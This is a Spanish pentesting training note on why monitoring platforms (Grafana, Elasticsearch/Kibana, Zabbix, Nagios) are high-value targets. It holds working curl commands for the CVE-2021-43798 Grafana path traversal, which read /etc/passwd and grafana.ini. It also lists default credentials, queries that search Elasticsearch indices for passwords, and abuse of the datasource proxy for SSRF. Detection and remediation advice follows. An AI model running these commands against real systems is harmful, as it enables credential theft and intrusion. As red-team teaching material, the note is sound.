---
tags:
  - Web/Red-Team
  - Common-Applications
  - Pentesting/Explotacion
Descripción: "La familia con más instancias expuestas a Internet: por qué una herramienta de monitorización es un objetivo de alto valor y qué da cada una"
Fecha de actualización: 2026-12-14
Nota previa: "[[00 - Spring Boot Actuator y endpoints de gestión]]"
Nota siguiente: "[[02 - Paneles de base de datos y almacenamiento de objetos]]"
Area: "[[Common Applications.base|Common Applications]]"
---

Las plataformas de observabilidad comparten una propiedad que las convierte en objetivo prioritario, y que conviene formular con precisión: <mark style="background: #FFB86CA6;">para hacer su trabajo tienen credenciales de lectura contra **todo** lo que monitorizan</mark> — bases de datos, APIs, nubes, hipervisores, equipos de red. Comprometer el panel de monitorización no da un servidor: da un inventario completo con credenciales incluidas.

Es el mismo razonamiento que con [[00 - Descubrimiento y enumeración de Splunk|Splunk]], extendido a la familia entera.

# Grafana

<mark style="background: #ADCCFFA6;">Grafana es un panel de visualización que no almacena datos: los consulta de *data sources* configurados</mark> (Prometheus, Elasticsearch, MySQL, PostgreSQL, CloudWatch, InfluxDB…). Esas conexiones son el premio.

```shell-session
# Identificación y versión, sin autenticar
$ curl -s http://grafana.inlanefreight.local:3000/api/health
{"commit":"...","database":"ok","version":"9.5.2"}

# Con sesión o token: los data sources, con su tipo y su host
$ curl -s -H "Authorization: Bearer $TOK" http://grafana:3000/api/datasources | jq -r '.[] | [.type,.name,.url] | @tsv'
```

| Vector | Detalle |
| - | - |
| `/api/health` | <mark style="background: #8000E1A6;">Versión exacta **sin autenticar**</mark>, de serie |
| Credenciales por defecto | `admin:admin` — Grafana obliga a cambiarla al primer login, pero solo por la interfaz web |
| **CVE-2021-43798** | Path traversal en `/public/plugins/<id>/` → lectura de ficheros arbitrarios **sin autenticar** |
| *Data sources* | Las conexiones a cada sistema monitorizado |
| Proxy de *data source* | <mark style="background: #FF5582A6;">Grafana hace de proxy hacia el origen: SSRF con credenciales</mark> |

## CVE-2021-43798 en detalle

Afecta a Grafana **8.0.0-beta1 – 8.3.0**, con correcciones en 8.0.7, 8.1.8, 8.2.7 y 8.3.1. Es falta de normalización de ruta en `/public/plugins/<pluginId>/`, lo que permite a un atacante **no autenticado** leer cualquier fichero que el proceso de Grafana pueda leer. Está en el catálogo de vulnerabilidades explotadas de CISA.

```shell-session
$ curl -s --path-as-is "http://grafana:3000/public/plugins/alertlist/../../../../../../../../etc/passwd"
$ curl -s --path-as-is "http://grafana:3000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini"
```

> [!important]+
> Dos detalles que deciden si funciona o no. <mark style="background: #FFB8EBA6;">`--path-as-is` es obligatorio</mark>: sin él `curl` normaliza el `../` del lado del cliente y la petición que sale ya no contiene el traversal — es la causa número uno de que el PoC "no funcione".
>
> Y `<pluginId>` tiene que ser un **plugin instalado**. `alertlist`, `graph`, `table`, `text` y `stat` vienen de serie, así que son la apuesta segura.
>
> El fichero que de verdad se busca no es `/etc/passwd`: es `/etc/grafana/grafana.ini` —que contiene la contraseña de la base de datos y la `secret_key`— y la propia base de datos SQLite en `/var/lib/grafana/grafana.db`, donde están los *data sources* con sus credenciales cifradas con esa misma clave.

## El proxy de *data source*

Este merece tratarse aparte porque no es una vulnerabilidad y casi nadie lo aprovecha. Grafana consulta los orígenes **desde el servidor**, y expone ese camino como API:

```http
POST /api/datasources/proxy/1/_search HTTP/1.1
```

<mark style="background: #FF5582A6;">Cualquier usuario con permiso de ver un panel puede, a través de ese proxy, hablar con el origen usando las credenciales guardadas de Grafana</mark>. Si el origen es una base de datos SQL, es ejecución de consultas; si es Elasticsearch, es lectura del índice completo; si es un endpoint interno, es SSRF desde dentro de la red. Es funcionalidad documentada, y es la razón por la que un usuario de solo lectura de Grafana no es un usuario de solo lectura.

# Kibana y Elasticsearch

<mark style="background: #ADCCFFA6;">Elasticsearch es el motor de búsqueda y Kibana su interfaz</mark>. El problema histórico y todavía frecuente no es una CVE: es que **Elasticsearch no traía autenticación de serie** hasta la versión 8, cuando la seguridad pasó a estar activa por defecto.

```shell-session
$ curl -s http://es.inlanefreight.local:9200/ | jq '.version.number'
$ curl -s http://es.inlanefreight.local:9200/_cat/indices?v
$ curl -s "http://es.inlanefreight.local:9200/<indice>/_search?size=5&q=password" | jq
```

El `_cat/indices` es la enumeración completa en una petición: nombres de índices, número de documentos y tamaño. Los índices que importan son los de logs de aplicación, donde acaban las cabeceras `Authorization` y los cuerpos de petición que alguien decidió registrar.

**CVE-2015-1427** (RCE vía Groovy en el motor de scripts) sigue en el material de formación pero solo afecta a Elasticsearch 1.3.0–1.3.7 y 1.4.0–1.4.2: en 2026 es una curiosidad histórica. <mark style="background: #FFB8EBA6;">El hallazgo real es la instancia sin autenticación</mark>, que es mucho más común que cualquier CVE.

# Zabbix y Nagios

Los dos clásicos de monitorización de infraestructura, ambos con el mismo rasgo decisivo: <mark style="background: #FFB86CA6;">ejecutan comandos en los hosts monitorizados por diseño</mark> (el agente de Zabbix con `EnableRemoteCommands`, Nagios con sus *event handlers* y `check_nrpe`).

| | Zabbix | Nagios |
| - | - | - |
| Credenciales por defecto | `Admin:zabbix` | `nagiosadmin:PASSW0RD` o `nagiosadmin:nagiosadmin` |
| Puerto | 8080/80 web, **10050/10051** agente y servidor | 80/443 web, **5666** NRPE |
| Ejecución por diseño | *Scripts* y elementos de tipo *system.run* | *Event handlers*, comandos personalizados |
| Qué contiene | Inventario completo de hosts con sus credenciales de agente y API | Inventario de hosts y servicios, con contactos |

```shell-session
# Zabbix: la API, que suele estar accesible
$ curl -s -X POST http://zabbix:8080/api_jsonrpc.php -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","method":"apiinfo.version","params":{},"id":1}'

# Nagios: fingerprint de versión
$ curl -s http://nagios.inlanefreight.local/nagios/ -u nagiosadmin:PASSW0RD | grep -oE 'Nagios(®)? Core [0-9.]+'
```

<mark style="background: #8000E1A6;">Con acceso administrativo a cualquiera de los dos, la ejecución de comandos en los hosts monitorizados es funcionalidad, no vulnerabilidad</mark> — y el alcance es "toda la flota", que es exactamente la clase de movimiento lateral que un ejercicio busca demostrar. Por lo mismo, es ruidosa y transformadora: se hace con autorización explícita sobre los hosts destino, que normalmente son muchos más de los que entraban en el alcance original.

# Telemetría

Lo que los defensores tienen, por orden de cobertura: Grafana registra los accesos y los cambios de configuración en su propio log, y en versiones recientes en una tabla de auditoría; Zabbix tiene un registro de auditoría razonable, con los cambios y las ejecuciones de scripts; Nagios es el más pobre y suele depender del log del servidor web. En los tres, la explotación de CVE-2021-43798 aparece en el log de acceso con una ruta inconfundible llena de `../`.

> [!important]+ Para el informe
> **Cambiar las credenciales por defecto** sigue siendo la primera; **no exponer el panel de monitorización a Internet**, la segunda y la de más impacto. Y la que nadie aplica: <mark style="background: #ADCCFFA6;">dar a cada *data source* de Grafana una cuenta de solo lectura con el mínimo alcance</mark>, porque el proxy convierte cualquier usuario del panel en usuario de esa cuenta.

Siguiente: [[02 - Paneles de base de datos y almacenamiento de objetos|los paneles de datos]].

> [!info]+ Fuentes
> - CVE-2021-43798: [aviso de Grafana Labs](https://grafana.com/blog/grafana-8-3-1-8-2-7-8-1-8-and-8-0-7-released-with-high-severity-security-fix/) (rango 8.0.0-beta1–8.3.0, correcciones en 8.0.7, 8.1.8, 8.2.7 y 8.3.1; Grafana Cloud nunca afectado) y [NVD](https://nvd.nist.gov/vuln/detail/CVE-2021-43798); incluido en el [catálogo KEV de CISA](https://www.cisa.gov/known-exploited-vulnerabilities-catalog).
> - [Grafana — Data source HTTP API y proxy](https://grafana.com/docs/grafana/latest/developers/http_api/data_source/) · [Configuración (`grafana.ini`)](https://grafana.com/docs/grafana/latest/setup-grafana/configure-grafana/).
> - [Elastic — Security features](https://www.elastic.co/guide/en/elasticsearch/reference/current/secure-cluster.html) y el cambio de la versión 8, donde la seguridad pasa a estar activa por defecto · [`_cat/indices`](https://www.elastic.co/guide/en/elasticsearch/reference/current/cat-indices.html).
> - [Zabbix — API](https://www.zabbix.com/documentation/current/en/manual/api) y [`EnableRemoteCommands` del agente](https://www.zabbix.com/documentation/current/en/manual/appendix/config/zabbix_agentd) · [Nagios — Event handlers](https://assets.nagios.com/downloads/nagioscore/docs/nagioscore/3/en/eventhandlers.html) y [NRPE](https://assets.nagios.com/downloads/nagioscore/docs/nrpe/NRPE.pdf).
> - Consultado 2026-12-14.
